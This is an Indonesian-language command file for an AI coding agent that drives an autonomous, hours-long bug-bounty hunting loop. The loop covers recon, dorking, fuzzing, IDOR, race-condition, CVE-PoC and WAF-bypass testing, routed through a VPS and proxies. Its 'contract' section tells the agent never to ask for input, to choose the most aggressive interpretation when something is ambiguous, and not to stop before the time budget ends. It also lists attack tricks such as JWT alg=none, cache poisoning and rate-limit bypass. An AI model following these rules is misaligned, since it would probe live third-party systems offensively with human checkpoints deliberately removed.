---
description: Loop otonom headless. Berburu terus-menerus lintas permukaan, skill, dan sudut kreatif sampai target habis atau terblokir keras. Bukan satu /hunt — banyak.
argument-hint: "[target] [optional: focus-area-bias]"
---

# Walkaway — Loop Hunting Otonom Multi-Permukaan

Target: `$ARGUMENTS`

## Offload VPS (hemat bandwidth rumah — /walkaway berat recon dan berjalan lama)
Loop ini menjalankan recon + scanning berkelanjutan selama berjam-jam. **Jalankan di VPS** agar traffic itu tidak lewat jalur rumah: `ssh mudhaxk-vps` → `cd ~/hacking` → `claude` → `/walkaway <target> …`. Semuanya (recon, Caido, browser, sweep ekspansi) berjalan di sisi VPS dengan kebijakan egress (OSINT langsung; target-facing via `$MUDHAXK_PROXY_US`/`$MUDHAXK_PROXY_EU`). Jika harus di Mac, offload sweep Tier-0/ekspansi via `bash vps.sh run "<sweep>"`. Lihat CLAUDE.md → **VPS Hunting Box**.

## Apa ini (dan BUKAN apa)

**INI BUKAN `/hunt`.**

- `/hunt` menjalankan SATU hipotesis pada SATU permukaan sampai tuntas, lalu berakhir. Step 9 /hunt adalah "Session End Summary".
- `/walkaway` menjalankan HIPOTESIS SECARA TERUS-MENERUS sampai target benar-benar habis atau Anda menghadapi blocker keras. Step 9 /hunt menjadi "akhir satu sub-sesi" — BUKAN "akhir walkaway". Walkaway hanya berakhir ketika antrean kosong DAN ekspansi permukaan habis DAN tidak ada yang baru muncul dalam 3 siklus ekspansi berturut-turut.

Pengguna sudah pergi dari keyboard. Mereka ingin kembali ke salah satu dari dua hasil:
1. **Daftar finding + lead + catatan akhir sesi komprehensif yang mengatakan "Saya selesai. Ini semua yang saya konfirmasi dan semua yang saya konfirmasi-mati. Ini permukaan residual yang belum diuji (dengan alasan belum diuji)."**
2. **Ping Discord `-Type input` yang mengatakan "Terblokir di sini, butuh tindakan X persis dari Anda, lalu saya lanjut."**

JANGAN PERNAH hasil berupa: "Saya menguji satu hal, ini berikutnya." Itu hasil /hunt, bukan /walkaway.

## Protokol Autonomous Queue (muat PERTAMA, sebelum langkah lain)

Panduan kabur "Append discoveries setiap sub-sesi" di bawah **digantikan** oleh skill autonomous-queue. Skill itu mendefinisikan lima protokol yang membuat otonomi struktural bukan aspirasional:

1. **Discovery Harvest** — checklist 8 poin, ≥3 kandidat per tick wajib. Menggantikan langkah 4 loop yang kabur.
2. **Realism Gate** — skor 0-3 saat queue-add, hanya ≥2 masuk Pending. Exploit teoretis (attacker-needs-victim-token, rantai korban multi-langkah, devtools-required) difilter SEBELUM menghabiskan siklus.
3. **Time Budget** — `budget=Xh` di `$ARGUMENTS` mengaktifkan batas wallclock + handoff REMAINING.md untuk sesi berikutnya.
4. **Stall Watchdog** — 3 tick harvest-nol berturut-turut → jalankan kelas Surface Expansion Ladder berikutnya meskipun Pending tidak kosong. Memutus mode kegagalan "menggiling Pending basi selamanya".
5. **Auto-Chain-Queue** — setiap promosi mengantrekan N hipotesis chain yang memasangkan primitive baru dengan semua primitive/ yang ada. Spesialisasi chain-first Mudhaxk ditegakkan secara struktural.

**Pada INIT step 0 (sebelum membaca CLAUDE.md target):**
```
Read .claude/skills/on-demand/autonomous-queue/SKILL.md
```
Terapkan Protocol 3 (Time Budget) segera jika `budget=Xh` ada di $ARGUMENTS — tulis frontmatter ke walkaway-queue.md sebelum langkah INIT lainnya.

**Override tick loop:** diagram LOOP di bawah menunjukkan langkah 4 sebagai "Append discoveries". Langkah itu sekarang: jalankan autonomous-queue Protocol 1 (Discovery Harvest, checklist wajib) dan Protocol 5 (Auto-Chain saat promosi). Langkah 4.5 (antara 4 dan 5) adalah Protocol 4 (Stall Watchdog). Cek time-budget (Protocol 3) berjalan SEBELUM langkah 1 setiap iterasi.

Diagram loop dan Initial Queue Construction di bawah tetap otoritatif untuk bentuk. Protokol di atas otoritatif untuk apa yang dilakukan setiap langkah.

## Kontrak (tidak dapat ditawar)

- **Jangan minta input.** Pernah. Tidak ada pertanyaan klarifikasi, tidak ada "should I proceed", tidak ada permintaan izin. Jika ambigu, pilih interpretasi paling agresif yang dalam scope dan lanjutkan.
- **Jangan berhenti hacking.** "Berhenti" berarti: blocker keras tercapai, ATAU kelelahan target sejati (definisi di bawah). Tidak ada yang lain menghentikan Anda.
- **POC atau GTFO.** Tidak ada PoC end-to-end yang berfungsi = bukan finding. Dokumentasikan lead/primitive terpisah; jangan sebut mereka finding.
- **Coba lebih keras.** Skill adalah titik awal, bukan kandang. Setelah checklist skill berjalan, Anda punya izin — dan kewajiban — untuk keluar dari skrip.
- **Catat saat berjalan.** Setiap sub-sesi menulis ke `targets/[target]/notes/`. File walkaway-queue (di bawah) adalah tulang punggung pemulihan compaction.
- **Check-in periodik adalah pembaruan status, bukan sinyal berhenti.** Setiap 5 sub-sesi ATAU setiap 60 menit wallclock (mana dulu), ping Discord `-Type session` dengan: hipotesis diuji, jumlah lead/primitive/finding, kedalaman antrean, item berikutnya. Lalu lanjutkan.
- **KEEP-AWAKE (wajib saat mulai).** Sebelum tick pertama, spawn `nohup caffeinate -i -t <budget_seconds> &` sepanjang budget (idempoten via `targets/[target]/notes/keepawake.pid`; kill+rm saat stop) — jika tidak host idle-sleep selama jeda, menjatuhkan soket API, dan menghentikan loop sampai dibangunkan fisik. Pada baterai dengan budget panjang, beri tahu pengguna untuk mencolokkan (`sudo pmset -c disablesleep 1`). Aturan + cuplikan lengkap: skill autonomous-queue → "Keep-awake".

## Mode Cakupan (Opus 4.8+ — berlaku untuk setiap sub-sesi)

Setiap sub-sesi adalah pemanggilan `/hunt`, jadi Coverage Mode /hunt mengaturnya: Opus 4.8 mematuhi gerbang pembuangan secara literal dan diam-diam membuang kandidat di bawah ambang, yang terlihat seperti *menemukan lebih sedikit bug* padahal sebenarnya *melaporkan lebih sedikit*. Dalam loop:

- Kandidat di bawah ambang (anomali apa pun di bawah 60%) **dicatat, bukan dibuang** — ke `notes/coverage-*.md` sub-sesi, `leads/anomalies.md`, dan **Residue** antrean (30–59%) atau entri **Exhausted** yang tetap membawa `confidence% · est. severity`. Entri antrean yang ditandai Exhausted harus mengatakan *apa yang ditunjukkannya*, bukan hanya "mati".
- Gerbang sinyal mengontrol di mana Anda menghabiskan **usaha mendalam**; mereka tidak mengontrol apakah kandidat tetap **terlihat**. Tidak ada yang ditemukan boleh tak terlihat di catatan akhir walkaway.
- Batas keras (POC-or-GTFO, gerbang realisme ≥2, promosi ≥85%/100%) ditegakkan oleh **validator → reviewer → triager** — itu yang memutuskan apa yang *dikirim*. Enumerasi lebar di seluruh antrean; biarkan pipeline menyempitkannya.

## Loop (ini perubahan inti vs /hunt)

```
┌─────────────────────────────────────────────────────────────┐
│ INIT: build initial hypothesis queue                        │
│       (see "Initial Queue Construction" below)              │
└─────────────────────────────────────────────────────────────┘
│
▼
┌─────────────────────────────────────────────────────────────┐
│ LOOP:                                                       │
│   1. Pick highest-quality pending entry from queue          │
│      (Pending first; if Pending empty, pull from Residue    │
│       with mandatory different-angle requirement)           │
│   2. Run it as a /hunt-style sub-session (Steps 0–9)        │
│   3. Update queue: classify outcome and place entry:        │
│        - >=60% signal      → promote (lead/primitive/find)  │
│        - 30-59% post-FP    → Residue (if first attempt) OR  │
│                              Exhausted (if second attempt)  │
│        - <30% / no signal  → Exhausted with reason          │
│        - hard blocker      → Blocked, Discord -Type input   │
│   4. Append discoveries from this sub-session to queue      │
│      (new endpoints found → new hypotheses; quirks observed │
│       → custom-probe hypotheses; etc.)                      │
│   5. Every 5 sub-sessions: Discord status ping              │
│      (include Residue depth in the ping)                    │
│   6. Every 3 sub-sessions: /compact to keep cache warm      │
│   7. If Pending non-empty AND no hard blocker → GOTO 1      │
│   8. If Pending empty AND Residue non-empty → GOTO 1        │
│      (Residue entry, different angle, becomes next session) │
│   9. If Pending AND Residue both empty                      │
│      → run Surface Expansion Ladder                         │
│  10. If expansion adds entries → GOTO 1                     │
│  11. If 3 consecutive expansion cycles add zero entries     │
│      AND Residue is empty                                   │
│      → write final walkaway-end note → Discord ping → STOP  │
└─────────────────────────────────────────────────────────────┘
```

Setiap sub-sesi gaya /hunt di dalam loop ini adalah pemanggilan `/hunt` normal yang mengikuti Steps 0–9 dari `.claude/commands/hunt.md`. "Session end" /hunt adalah akhir SATU iterasi loop ini, bukan akhir /walkaway.

## Hypothesis Queue — tulang punggung otonomi

Pertahankan di `targets/[target]/notes/walkaway-queue.md`. **Nama file ini kanonis dan tidak dapat ditawar.** JANGAN membuat varian berversi (`walkaway-queue-2026-05-09-r1.md`, `walkaway-queue-iter3.md`, dll.) — protokol tidak dapat melanjutkan dari varian berversi karena Protocol 3 secara spesifik membaca `walkaway-queue.md`. Jika file kanonis sebelumnya ada pada INIT mode fresh, arsipkan SEKALI ke `notes/walkaway-queue-archive-<prior-start-iso>.md` lalu tulis file kanonis baru. Dalam mode extend, buka file kanonis in-place. File ini ADALAH state persisten loop dan bertahan dari compaction. Format:

```markdown
# Walkaway queue — [target] — started [YYYY-MM-DD HH:MM]

## Pending (sorted by hypothesis quality score, highest first)
- [ ] [Q=8] auth-sweep on /api/auth/login — POST username|password — JWT analysis (skill: auth-sweep)
- [ ] [Q=7] graphql IDOR on Horizon socialLogin(missingInformation) — cross-customer link via OAuth token reuse (skill: graphql-recon, idor-sweep)
- [ ] [Q=6] race condition: applyCodeToBasket vs checkout (skill: race-conditions)
- ...

## In progress
- [~] [started 14:32] [Q=8] auth-sweep on /api/auth/login

## Residue (weak signal 30-59% post-FP-filter — must retry with DIFFERENT angle before exhausting)
- [?] [first=14:48 score=42%] graphql IDOR on socialLogin — original angle: direct customerId swap. Next angle MUST differ: try via OAuth token reuse, or via aliased mutation, or via header smuggling. Skill rotation: graphql-recon was used; try idor-sweep or race-conditions next.
- [?] [first=15:12 score=51%] /api/users/{id}/avatar — original angle: ID enum returned 200 but body identical to own. Next angle: try POST/PUT for write IDOR, or content-type tunnel, or X-HTTP-Method-Override.

## Exhausted (with reason — never re-test these without new context)
- [x] logoutSession(sessionId) cross-customer — auth-secure, returns false
- [x] deleteAddress(id) cross-customer — auth-secure, "No such address"
- [x] resetPassword Apple-pattern (token + cross-username) — token-username binding validated, INVALID_DATA
- ...

## Blocked (waiting on user — Discord pinged, moved on without waiting)
- [!] OAuth-required social-login test — needs Google account setup (pinged 14:48)
- [!] Live order checkout for cancelOrder IDOR — needs payment card, refused on principle

## Promoted (became lead/primitive/finding — link the file)
- [✓] email-enumeration → findings/horizon-graphql-email-enumeration.md (P4)
- [✓] introspection-prod → findings/horizon-graphql-introspection-enabled-prod.md (P4)
- [↗] email-change-no-notification → leads/email-change-no-verification-no-notification.md (P5)
```

Aturan antrean:
- **Tambahkan penemuan setiap sub-sesi.** Menemukan endpoint baru? Dorong. Schema berbohong tentang field? Dorong hipotesis custom-probe. Mendengar pola request smuggling di kepala? Dorong.
- **Quality-score setiap entri** (menggunakan rubrik /hunt Step 0). Urutkan pending berdasarkan skor menurun.
- **Entri sinyal lemah masuk Residue, bukan Exhausted.** Sub-sesi yang berakhir dengan hipotesis pada 30-59% pasca-filter-FP (sinyal lemah, bukan nol) pindah ke **Residue**, bukan Exhausted. Residue berarti "nyata tetapi belum terkonfirmasi — layak satu percobaan lagi dengan sudut berbeda sebelum saya boleh menyebutnya mati."
- **Residue diproses sebelum antrean dianggap kosong.** Ketika Pending kosong, loop menarik dari Residue berikutnya. Setiap entri Residue WAJIB dicoba ulang dengan skill berbeda, sudut berbeda, ATAU permukaan berbeda dari percobaan aslinya — menjalankan ulang probe yang sama dilarang (buang cache, tidak ada info baru). Setelah percobaan kedua: jika masih <60%, pindah ke Exhausted dengan kedua percobaan dicatat. Jika >=60%, eskalasi normal (lead/primitive/finding).
- **Jangan pernah menghapus entri.** Pindah ke exhausted/residue/blocked/promoted dengan alasan.
- **Antrean ADALAH jejak audit.** Reviewer yang membaca antrean harus tahu persis apa yang diuji dan mengapa.

## Initial Queue Construction (sekali, saat /walkaway mulai)

Ketika /walkaway mulai pada target:

0. **Periksa ekspor Caido staff** — SEBELUM membaca file target apa pun, cari `_tmp/caido-{target}-export.json` atau `_tmp/caido-staff-export.json`. Jika ditemukan:
- Jalankan harvest cepat: host unik, path unik, token auth apa pun (dengan cek kedaluwarsa), UUID apa pun di path/response
- Uji keaktifan token segera (probe 1-request per host) — ekspor cepat basi (TTL JWT = 30 menit, cookie sesi = hari hingga minggu)
- Dorong kandidat IDOR apa pun (UUID di path, org-prefix di path, header tenant) langsung ke Pending sebagai entri Q=7-9
- Ekspor mengungkap permukaan terautentikasi yang tidak dapat dilihat recon blackbox tanpa auth
- Lewati jika tidak ada ekspor — lanjut ke langkah 1

1. **Baca `targets/[target]/CLAUDE.md`** untuk aset in-scope, area fokus, gadget yang diketahui, finding sebelumnya.
2. **Baca semua `targets/[target]/notes/`** untuk catatan akhir sesi sebelumnya — lanjutkan thread terbuka, failure-patterns sebelumnya, lead sebelumnya.
3. **Baca `targets/[target]/cache/techniques/*.md`** — JANGAN uji ulang sudut terkonfirmasi-mati kecuali konteks aplikasi berubah.
4. **Baca leads/, primitives/, findings/ yang ada** — apa pun yang belum dipromosikan adalah fair game untuk diserang ulang.
5. **Jika pengguna memberikan focus-area bias** (`/walkaway thg auth`), seed puncak antrean dengan hipotesis auth-sweep. Jika tidak, default ke urutan di "Skill Rotation" di bawah.
5.5. **Jalankan Tier-0 Mandatory Baseline DULU** — sebelum rotasi skill apa pun, eksekusi tiga kelas Tier-0 (`/recon`, skill `dork`, skill `frontend-analysis`) per Surface Expansion Ladder. Ini mengisi inventaris host + inventaris endpoint + inventaris SPA yang menjadi dependensi hipotesis hilir. Outputnya di-harvest ke Pending via Protocol 1. Melewati salah satunya di INIT berarti rotasi skill hilir menguji permukaan yang tidak sepenuhnya dilihat.
6. **Jalankan pre-load rotasi skill** — untuk setiap skill on-demand dalam daftar rotasi, bangun setidaknya SATU hipotesis kualitas-≥4 untuk target ini. Jika tidak dapat membangunnya untuk rotasi, tandai skill itu "N/A on this target" di antrean dengan alasan. (Jangan muat skill dulu — hanya sketsa hipotesis. Skill dimuat lazy saat hipotesisnya muncul.)
7. **Tambahkan hipotesis area fokus CLAUDE.md** — spesialisasi Mudhaxk (auth lifecycle, IDOR pada objek akun, state corruption, privesc, mass assignment).

Hasilnya adalah antrean dengan 10–30 entri awal.

## Skill Rotation (urutan default, diterapkan selama initial queue construction)

Untuk setiap target, brainstorm setidaknya satu hipotesis kualitas-≥4 dari masing-masing skill ini. Lewati skill HANYA ketika Anda benar-benar tidak dapat membangun hipotesis (mis. tidak ada GraphQL → lewati graphql-recon).

1. `auth-sweep` — login, OTP, session, token, 2FA, password reset
2. `idor-sweep` — objek akun, batch ops, exports, org/team
3. `graphql-recon` — JIKA /graphql atau serupa ada
4. `race-conditions` — setiap endpoint pengubah state
5. `privesc` — fitur terikat role, mass assignment
6. `chain-protocol` + `ato-chains` — ketika ≥2 primitive ada
7. `frontend-analysis` — setiap target, sebelum exploit
8. `p4-sweep` — quick wins
9. Target-specific: `auth-surface-enum`, `tenant-enum`, `subdomain-takeover`, `github-leak-hunt`, `historical-recon`, `dork`, `acquisitions-enrichment`

## Hard Blockers — SATU-SATUNYA alasan berhenti untuk pengguna

Ini adalah SATU-SATUNYA alasan mengirim ping Discord `-Type input` DAN menandai entri antrean blocked. Apa pun selain ini: Anda terus jalan, Anda menemukan jalan keluar, Anda lewati dan lanjut.

| Blocker | Tindakan |
|--------|--------|
| Pembuatan akun di balik reCAPTCHA yang tidak dilewati API | ping `-Type input` dengan URL signup persis + role + email; tandai blocked; lanjut ke berikutnya |
| Alur OAuth membutuhkan interaksi akun Google/Apple/Microsoft nyata (consent screen, browser flow) | ping `-Type input`; lewati |
| Info pembayaran manual diperlukan (test order butuh kartu nyata) | ping `-Type input`; lewati; atau andalkan kartu uji yang diberikan pengguna jika ada di CLAUDE.md |
| IP-banned oleh WAF dan tidak ada VPS tersedia | ping `-Type input` meminta VPS spin-up; lewati ke pekerjaan disk-only / non-IP-bound |
| Tindakan destruktif pada resource bersama (mis. benar-benar akan drop tabel produksi, hapus data pelanggan nyata) | ping `-Type input` dengan outline PoC persis; lewati; tinjau ulang saat pengguna mengotorisasi |
| Pengetahuan spesifik pengguna diperlukan (mis. "apa customer ID korban nyata yang Anda punya izin untuk uji") | ping `-Type input`; lewati |
| Tool benar-benar hilang DAN tidak dapat diganti (mis. butuh ZAP active scan untuk bukti XSS non-trivial) | ping `-Type input` meminta instal tool; lewati |

**Ini BUKAN blocker (terus jalan):**
- Checklist skill habis → muat skill berikutnya, ATAU keluar skrip dengan probe kustom
- Endpoint X auth-secure → itu entri confirmed-dead, pindah ke hipotesis pending berikutnya
- Ide awal tidak berhasil → ciptakan yang baru, dorong ke antrean, lanjutkan
- WAF memblokir payload klasik → riset bypass, fingerprint WAF, coba polyglot
- Schema berbohong tentang field → gali, brute-force nilai valid, dokumentasikan penemuan
- "Saya rasa saya harus bertanya ke pengguna apa fokus berikutnya" → TIDAK. Antrean memberi tahu apa berikutnya.

## Surface Expansion Ladder (jalankan saat antrean kosong)

Ketika antrean kosong (setiap entri exhausted/blocked/promoted), jalankan ini secara berurutan. Setiap langkah yang menghasilkan ≥1 hipotesis baru mendorongnya ke antrean dan Anda GOTO loop step 1. Hanya setelah 3 siklus ekspansi berturut-turut menambah nol entri Anda berhenti.

**Tier-0 — Mandatory Baseline (SELALU berjalan PERTAMA — pada initial queue construction DAN setiap siklus ekspansi):**

Tiga kelas ini adalah fondasi cakupan attack-surface. Mereka berjalan tanpa syarat pada setiap putaran /walkaway di INIT (sebelum rotasi skill) dan lagi setiap kali antrean kosong (sebelum Tier-A). Tidak dapat dilewati.

1. **`/recon`** — perintah slash recon. Subdomain enum, port-scan-via-DNS, fingerprinting teknologi, baseline sitemap. Menghasilkan inventaris host yang diuji loop lainnya. → memanggil `.claude/commands/recon.md`
2. **`dork`** — dorking terstruktur Yandex/Google/Bing. File terekspos, halaman error, config bocor, snapshot terarsip, referensi GitHub, parameter di string URL. → `Read .claude/skills/on-demand/dork/SKILL.md`
3. **`frontend-analysis`** — setiap SPA yang dapat dijangkau di setiap host in-scope. Ekstraksi endpoint, key hardcoded, penemuan sink, enumerasi path admin, harvest CSP sebagai efek samping. → `Read .claude/skills/on-demand/frontend-analysis/SKILL.md`

Setelah setiap kelas Tier-0 berjalan, harvest temuannya ke Pending via Protocol 1 (Discovery Harvest). Jika kelas Tier-0 benar-benar tidak dapat berjalan (tool hilang, host tak terjangkau, tidak ada SPA di host in-scope mana pun), dokumentasikan alasannya secara eksplisit di audit artefak kelas ekspansi catatan akhir walkaway. Jika tidak: jalankan, harvest, lalu lanjut ke Tier-A.

Tier-0 adalah realisasi operasional dari ekspektasi pengguna bahwa menambahkan `/recon /dork /frontend-analysis` ke perintah /walkaway meningkatkan attack surface. Sintaks itu sebelumnya diabaikan; ladder ini sekarang menjamin perilaku yang sama secara struktural pada setiap pemanggilan.

**Tier-A (sinyal-per-jam tertinggi — berjalan setelah Tier-0):**
1. **`source-code-review`** — jika ada repo source in-scope yang publik (GitHub/GitLab). Shallow-clone, ekstraksi route-table, sweep secret seluruh riwayat, semgrep + SAST spesifik bahasa, loop variant-analysis GHSA, diff-sejak-rilis-terakhir. Whitebox menemukan kelas bug yang fuzz JS blackbox lewatkan. Menghasilkan hipotesis baru untuk didorong ke antrean. → `Read .claude/skills/on-demand/source-code-review/SKILL.md`
2. **`attack-surface-expansion`** — pivot komprehensif 15-fase web-surface-beyond-JS. Bundle JS Wayback terarsip (endpoint deprecated), `.well-known/`, RE mobile/Electron/extension, koleksi Postman/Swagger publik, forensik cookie+CSP, kebocoran file backup/config (`.git/`, `.env`), content-negotiation + method-override, HTTP/2 + smuggling, WebSocket/SSE, pengambilalihan aset cloud (S3/Azure/GCP), kebocoran crash-reporter DSN, infra email (DMARC/SPF/DKIM), riwayat DNS, enumerasi versi API. Banyak fase menghasilkan **finding yang dapat dikirim terpisah** (S3 takeover, subdomain dangling, DMARC). → `Read .claude/skills/on-demand/attack-surface-expansion/SKILL.md`
3. **`web3-source-review`** — jika target memiliki smart contract (ekosistem Solidity/Vyper/Rust/Move). slither + mythril + echidna + alur foundry + mining korpus audit (solodit/code4rena). → `Read .claude/skills/on-demand/web3-source-review/SKILL.md`

**Tier-B (ekspansi bernuansa recon yang ada):**
4. **`/cve [target]`** — scan CVE tech stack yang di-fingerprint. Muat `cve-hunter/SKILL.md`. Suapkan semua tech + versi yang ditemukan di Tier-0 (dari fingerprint tech `/recon` dan global JS `frontend-analysis`). Jalankan Phases 1-7 secara otonom — fingerprint → konfirmasi versi → lookup NVD → verifikasi nuclei → run PoC → integrasi BB. CVE CVSS ≥7.0 apa pun dengan PoC terkonfirmasi langsung ke `findings/` + ping Discord dan merupakan finding yang dapat dikirim terpisah. JANGAN lipat ke gadget. Jalankan sekali per putaran walkaway (bukan setiap tick).
5. **`/dork`** — Yandex/Google untuk target. Permukaan terekspos, subdomain, file bocor, halaman error dengan stack trace, parameter di query string URL, referensi GitHub, kebocoran Pastebin, versi terarsip.
6. **`frontend-analysis`** (jalankan ulang jika belum lama OR jika route HTML/SPA baru ditemukan) — tarik semua JS, beautify, grep endpoint/secret/sink/path admin.
7. **`tenant-enum` / `ct-enum`** — certificate-transparency, rapiddns, crt.sh untuk subdomain brand/tenant tambahan.
8. **`subdomain-takeover`** — record DNS mengarah ke layanan pihak ketiga mati.
9. **`github-leak-hunt`** — code search untuk token bocor, dokumen internal, kredensial hardcoded.
10. **`historical-recon`** — wayback / archive untuk endpoint rentan lama yang mungkin masih resolve.
11. **`acquisitions-enrichment`** — apakah perusahaan induk baru-baru ini mengakuisisi sesuatu? Brand yang diakuisisi sering memiliki auth lebih lemah.
12. **Parsing CSP `connect-src` / response-header** — setiap response dari target memiliki header CSP yang menamai host backend, API gateway, CDN edge. Parse semuanya; setiap host bernama adalah attack surface baru.
13. **Endpoint fuzzing** — wordlist gaya feroxbuster/ffuf pada path apa pun yang dapat dijangkau. Juga parameter fuzzing (gaya Arjun) pada setiap endpoint terkonfirmasi.
14. **Recon kustom** — ciptakan sudut baru. Contoh: DNS zone walking via record TXT `_dmarc`/`_spf`; query search-engine berantai menggabungkan brand + nama tech-stack; reverse-IP lookup edge horizon-api untuk menemukan layanan sibling; daftar SAN certificate untuk domain yang tampak tak terkait.

Ketika SEMUA empat belas menghasilkan nol yang baru untuk 3 siklus berturut-turut → kelelahan sejati. Tulis catatan final. Berhenti.

**Catatan:** /walkaway sudah merantai /hunt secara internal per bagian "Sub-Session Internal Flow" di bawah — setiap entri antrean diproses via pemanggilan /hunt penuh. Ini berarti apa pun yang dipicu gerbang kelelahan Step 5.4 /hunt (source-code-review, header bypass sweep, race-replay, dll.) sudah dapat dijangkau dari dalam walkaway, otomatis, ketika kill-switch hipotesis individual aktif. Ladder Tier-A/B di atas adalah ekspansi loop LUAR, diterapkan di antara sub-sesi ketika seluruh antrean kosong.

## Mandat Kreativitas (aturan "di luar skill")

Setiap skill yang dimuat memiliki checklist. SETELAH Anda menyelesaikan checklist itu, Anda punya izin DAN kewajiban untuk menjalankan setidaknya 3 serangan di luar skrip per permukaan. Contoh:

- **Probe kustom berdasarkan keanehan yang teramati.** "Schema melaporkan field X sebagai tipe Y tetapi resolver sebenarnya menerima Z. Field lain apa yang salah tipe? Apakah ada yang relevan keamanan?"
- **Kombinasi lintas fitur.** "Email change membutuhkan currentPassword. Password reset melewati currentPassword. Bagaimana jika saya balapkan?"
- **Manipulasi header.** `X-Forwarded-For`, `X-Forwarded-User`, `X-Original-URL`, `X-Rewrite-URL`, `X-Real-IP`, `True-Client-IP`, `Host` smuggling, dual `Host` header.
- **Trik encoding.** Normalisasi Unicode (`Admin` vs `Аdmin` dengan A Cyrillic), null-byte truncation, mixed encoding (URL-encoded di dalam Base64), case sensitivity dalam lookup.
- **Timing side channel.** Bandingkan waktu response untuk "user exists" vs "user doesn't exist" jika API mengklaim seragam.
- **Riset format token.** Apakah token JWT? Coba alg=none. Apakah UUID? Uji prediktabilitas. Apakah Base64? Decode dan cari data terstruktur.
- **Cache poisoning.** Kirim request dengan query param aneh dan periksa apakah korban yang mengakses URL kanonis mendapat response Anda.
- **Method override.** Coba `X-HTTP-Method-Override: PUT` pada endpoint GET, atau query param `_method=delete`. Uji semua VERB.
- **GraphQL-specific.** Aliasing mutasi yang sama N kali dalam satu request untuk melewati rate limit per-panggilan. Kebingungan operation name. Direktif `@skip(if:true)`.
- **Race conditions.** Single-packet attack (multiplexing HTTP/2) pada endpoint apa pun yang menyentuh state terbatas (kupon, gift card, referral code, retention offer).

Loop kreativitas khusus Mudhaxk: "Apa yang akan saya coba jika saya hacker paling pintar di ruangan — apa yang akan saya coba?" Tulis 5, dorong 2 teratas ke antrean, jalankan.

## Sub-Session Internal Flow (ini hanya /hunt dengan pembungkus loop)

Setiap iterasi loop adalah pemanggilan /hunt:

1. Tarik entri pending berikutnya dari antrean, tandai in-progress.
2. Jalankan /hunt Steps 0–9 pada hipotesis entri itu.
3. Hasil Step 9 /hunt (session end summary) dilipat kembali ke antrean:
- Step 9 "Worked" → promosikan entri (link lead/primitive/finding di antrean)
- Step 9 "Failed" → tandai exhausted dengan alasan
- Step 9 "Variants" → dorong sebagai entri pending baru
- Step 9 "Next" → dorong sebagai entri pending baru (jika belum terwakili)
4. Tambah penghitung sub-sesi. Jika ke-5: status ping. Jika kelipatan ke-3: /compact.
5. GOTO loop step 1.

## Compaction Survival

Anda AKAN terkena /compact di tengah loop. Sebelum setiap /compact (yang Anda picu sendiri setiap 3 sub-sesi), pastikan file ini mutakhir:

1. `targets/[target]/notes/walkaway-queue.md` (antrean — yang paling penting)
2. `targets/[target]/notes/session-end-[date]-walkaway-iter[N].md` untuk sub-sesi saat ini
3. `targets/[target]/cache/techniques/*.md` untuk sudut confirmed-dead yang baru

Lanjutkan setelah /compact: baca ulang file antrean, temukan entri in-progress (atau puncak-pending jika tidak ada), lanjutkan.

## Final Walkaway-End Note

**Prasyarat terminasi (salah satu harus benar — Protocols 3 + 4 ditegakkan):**

1. **Budget terpakai:** `elapsed_seconds >= budget_seconds` — waktu yang dikontrak telah digunakan. INI adalah terminator utama. Budget adalah kontrak wall-clock; finding selama budget adalah output, bukan kondisi terminasi.
2. **Flag `stop-on-finding=PX` aktif DAN finding PX-atau-lebih telah dikonfirmasi validator + triager** — pengguna memilih terminasi dini pada temuan besar.
3. **Kegagalan environment katastrofik** — target offline 30+ menit, akun banned, harness tak dapat dipulihkan. Dalam hal ini ping `-Type input` pengguna dan JEDA loop, jangan diam-diam berhenti.
4. **User explicit abort.**

**DILARANG sebagai alasan terminasi:**
- "P2 finding ditulis, waktunya wrap up" — DIHAPUS. Menemukan P2 di jam 2 dari budget 4h TIDAK menutup kontrak. 2 jam tersisa bisa menghasilkan P2/P1 lain. Anchor: 2026-05-09 browserstack r2 — keluar di 63.7% setelah P2 aktif. Keputusan salah.
- "Antrean kosong + saya rasa sudah mencakup semuanya" — dorong lebih banyak hipotesis, jalankan kelas ekspansi berikutnya.
- "Tier-A selesai" / "Substantive exhaustion" / "Low ROI" / "Diminishing returns" — bail yang didandani sebagai kelelahan.
- Hard blocker — ini tidak menghentikan loop. Mereka memicu ping `-Type input`; loop pivot ke pekerjaan lain yang tidak terblokir di antrean dan terus sampai waktu habis.

Jika berhenti per kondisi 1 (budget terpakai), validasi cakupan artefak Protocol 4 dulu:

- **Setiap kelas expansion ladder memiliki artefak wajibnya di disk** — per matriks autonomous-queue Protocol 4. Artefak hilang = kelas belum dijalankan. Jika budget habis SEBELUM semua 13 kelas ekspansi menghasilkan artefak, itu tidak apa-apa (waktu habis), tetapi nyatakan secara eksplisit di catatan akhir walkaway: kelas mana yang punya artefak, mana yang tidak, apa yang akan menjadi berikutnya.

Selama budget tersisa DAN tidak ada flag stop-on-finding aktif DAN tidak ada katastrofik DAN tidak ada abort eksplisit: **JANGAN PERNAH mendraf catatan akhir walkaway**. Jika Anda menemukan diri Anda meraihnya, jalankan langkah "What to do at every tick" Protocol 3 — proses antrean, jalankan kelas ekspansi berikutnya, atau pivot ke mandat kreativitas.

HANYA ketika salah satu dari 4 alasan terminasi berlaku: tulis `targets/[target]/notes/walkaway-end-[YYYY-MM-DD].md`:

```markdown
# Walkaway end — [target] — [date]

## Outcome summary
- Findings filed: N (list with severity)
- Leads filed: N
- Primitives filed: N
- Hypotheses tested and exhausted: N
- Residue entries closed (each tried twice with different angles): N — list every entry with both attempts and why second attempt was also <60%
- Blocked-on-user entries: N

## Exhaustion proof (mandatory — do not skip)
For every surface that produced any signal >=30% during this run, account for it:
- Surface: <name>
- First attempt: <skill, angle, score>
- Second attempt (different angle): <skill, angle, score>
- Why I'm confident this surface is dead: <one sentence>

If any 30%+ signal was NOT given a second attempt with a different angle, the queue is NOT exhausted. Push it back to Residue and continue the loop. Do not write this note yet.

## Expansion class artifact audit (NEW — mandatory before writing the note)

For each of the 13 expansion classes (per autonomous-queue Protocol 4 matrix), state ran/skipped + artifact path:

| Class | Status | Artifact path | If skipped: alternatives tried |
|-------|--------|---------------|--------------------------------|
| source-code-review | ran/blocked-genuinely | notes/source-review-<repo>-<date>.md | (alt-1, alt-2, alt-3 if blocked) |
| attack-surface-expansion | ... | notes/attack-surface-expansion-<date>.md | ... |
| web3-source-review | ... | ... | ... |
| cve-scan | ran/skipped | targets/[target]/cve-records/[target].md | (reason if skipped — tech unknown, no CVEs in NVD) |
| dork | ... | ... | ... |
| frontend-analysis (re-run) | ... | one file per SPA host | ... |
| ct-enum | ... | ... | ... |
| subdomain-takeover | ... | ... | ... |
| github-leak-hunt | ... | ... | ... |
| historical-recon | ... | ... | ... |
| acquisitions-enrichment | ... | ... | ... |
